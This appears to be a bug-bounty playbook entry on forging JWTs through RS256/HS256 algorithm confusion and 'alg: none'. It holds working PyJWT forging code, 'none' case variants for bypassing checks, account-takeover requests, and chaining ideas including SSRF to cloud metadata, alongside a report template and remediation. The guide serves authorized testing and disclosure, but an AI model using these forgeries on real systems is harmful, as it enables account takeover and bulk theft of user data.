# 41 - Authentication - JWT Forge Account Takeover

## Summary

This guide covers JWT algorithm confusion and key confusion attacks that let you forge authentication tokens and take over any user account. You bypass signature validation by abusing the JWT library's trusted behavior: switching the algorithm from RS256 to HS256 using the leaked public key, or sending `alg: none`.

## Attacker Mindset

"Every JWT is a potential skeleton key. I do not need to crack the private key. I just need to find one leaked public key, one misconfigured library, or one endpoint that skips validation. The server tells me the algorithm in the token header -- and many implementations trust whatever I put there."

You think in three directions:

1. **Algorithm confusion**: The server uses RS256 (asymmetric). The public key is exposed -- in the JS bundle, in a `.well-known` endpoint, in an API response, or in the source code. You take that public key, switch the JWT header to HS256 (symmetric), and sign a forged token using the public key as the HMAC secret. The server verifies using its own public key string as the HMAC secret and accepts your token.

2. **None algorithm**: You set `"alg":"none"` in the JWT header. Vulnerable libraries accept tokens with no signature at all. The server skips verification entirely.

3. **Weak HMAC secret**: The server uses HS256 with a guessable secret like `"secret"`, `"password"`, the app name, or the company name.

## Impact Amplification Strategy

Do not stop at forging a single user token. Amplify impact by:

- Forging the admin user's token (e.g., `sub: admin` or `sub: 1`). Demonstrating full admin access proves critical severity.
- Targeting service accounts or machine users that have elevated API privileges.
- Combining forged tokens with IDOR vulnerabilities to access resources across all tenants.
- Showing data extraction at scale: "With a single forged admin token, I exported 2.4 million user records via `GET /api/v2/admin/users/export`."

You demonstrate maximum impact by forging the highest-privilege token in the system.

## Attack Chain

### Step 1: Reconnaissance for public key

You locate the public key used for JWT verification. Common locations:

- `GET /.well-known/jwks.json`
- `GET /api/v1/jwks`
- Embedded in JavaScript bundle: search for `"-----BEGIN PUBLIC KEY-----"`
- Exposed in API responses under `jwks` or `public_key` fields
- In mobile app APK assets or iOS app bundle resources

If you find an RS256 public key, you extract it into a file called `public.pem`.

### Step 2: Extract the public key

You write the key to a PEM file:

```
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA...
-----END PUBLIC KEY-----
```

### Step 3: Forge a token using algorithm confusion

You install PyJWT or use `jwt_tool`:

```bash
pip install pyjwt
python3 -c "
import jwt
# Public key as HMAC secret
pub_key = open('public.pem').read()
payload = {
    'sub': '1',
    'role': 'admin',
    'iat': 1680000000,
    'exp': 1999999999
}
token = jwt.encode(payload, pub_key, algorithm='HS256')
print(token)
"
```

You send this forged token in the `Authorization: Bearer <token>` header.

### Step 4: Test the `alg: none` bypass

When you cannot find the public key, you try the `none` algorithm:

```python
import jwt
payload = {'sub': '1', 'role': 'admin', 'iat': 1680000000, 'exp': 1999999999}
token = jwt.encode(payload, key='', algorithm='none')
```

If the server rejects lowercase `none`, you try variations:

- `"alg": "None"`
- `"alg": "NONE"`
- `"alg": "nOnE"`
- `"alg": "none"` with `"typ": "JWT"`
- `"alg": "none"` with a removed signature segment (header.payload.)

### Step 5: Validate the forge

You access a protected admin endpoint:

```http
GET /api/v2/admin/users HTTP/1.1
Host: target.com
Authorization: Bearer <forged_token>
```

A 200 response with admin data confirms the exploit.

### Step 6: Escalate to account takeover

You change the `sub` claim to target any user ID:

```python
payload = {'sub': 'victim_user_id', 'role': 'user', ...}
```

Then access their resources:

```http
GET /api/v2/users/victim_user_id/profile HTTP/1.1
Authorization: Bearer <forged_token>
```

You return their full PII -- email, phone, address, payment methods.

## CVSS Vector & Score

**CVSS v3.1: 9.1 Critical (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N)**

- **AV:N** (Network): Attacker sends requests from any network.
- **AC:L** (Low): Exploitation requires no special conditions. The public key is discoverable through normal reconnaissance.
- **PR:N** (None): Attack requires no authentication -- you forge your own.
- **UI:N** (None): No user interaction required.
- **S:U** (Unchanged): Compromise stays within the application.
- **C:H** (High): Full data confidentiality loss -- all user data exposed.
- **I:H** (High): Attacker impersonates any user, modifies data.
- **A:N** (None): Availability is not directly impacted.

## Chaining Opportunities

- **JWT Forge + IDOR = Critical**: Forge an admin token, then access any user's private resources via IDOR (`GET /api/v2/users/{id}/payment-methods`). No authorization boundary exists once you control the JWT.
- **JWT Forge + Mass Assignment = RCE**: Forge a service token, then use mass assignment to set `is_admin: true` or inject server-side prototype pollution for remote code execution.
- **JWT Forge + SSRF = Internal Network Compromise**: Forge an internal service token, then use SSRF to access internal admin panels, cloud metadata endpoints (`http://169.254.169.254/`), or database administration interfaces.
- **JWT Forge + No Rate Limiting = Data Exfiltration**: Forge users in bulk, iterate through user IDs, and exfiltrate the entire user database.

Chaining impact: **CVSS 9.9 Critical** -- full system compromise with data exfiltration.

## Report Template

**Summary**: The application uses RS256-signed JWTs for authentication but exposes the public key at `GET /.well-known/jwks.json`. The JWT verification library accepts HS256-signed tokens when the server configures the public key as the verification key. This lets you forge valid tokens for any user.

**Steps to Reproduce**:

1. You retrieved the public key from `https://target.com/.well-known/jwks.json`:
   ```json
   {"keys":[{"kty":"RSA","n":"...","e":"AQAB"}]}
   ```
2. You converted this key to PEM format and wrote it to `public.pem`.
3. You generated a forged admin token using the public key as an HMAC secret:
   ```python
   jwt.encode({'sub': '1', 'role': 'admin'}, open('public.pem').read(), algorithm='HS256')
   ```
4. You sent a request to `GET /api/v2/admin/users` with `Authorization: Bearer <forged_token>`.
5. The server returned 200 with the full user database (proof attached).

**Impact**: An unauthenticated attacker forges tokens for any user, including administrators. This exposes all user data, enables account takeover, and leads to complete application compromise.

**Remediation**: Pin the JWT algorithm on both client and server. Use only asymmetric algorithms (RS256/ES256). Reject any token where the algorithm does not match the expected value. Never use the public key as an HMAC secret.

## Business Risk

**$2 million+ annual fraud exposure**. A forged JWT lets attackers take over any account, including administrators. Financial loss from unauthorized transactions, PII exposure triggering GDPR fines (up to 4% of global revenue), and complete database exfiltration. Customer trust erodes with every compromised account. Regulatory liability includes SOX, HIPAA, and PCI-DSS violations depending on data type.
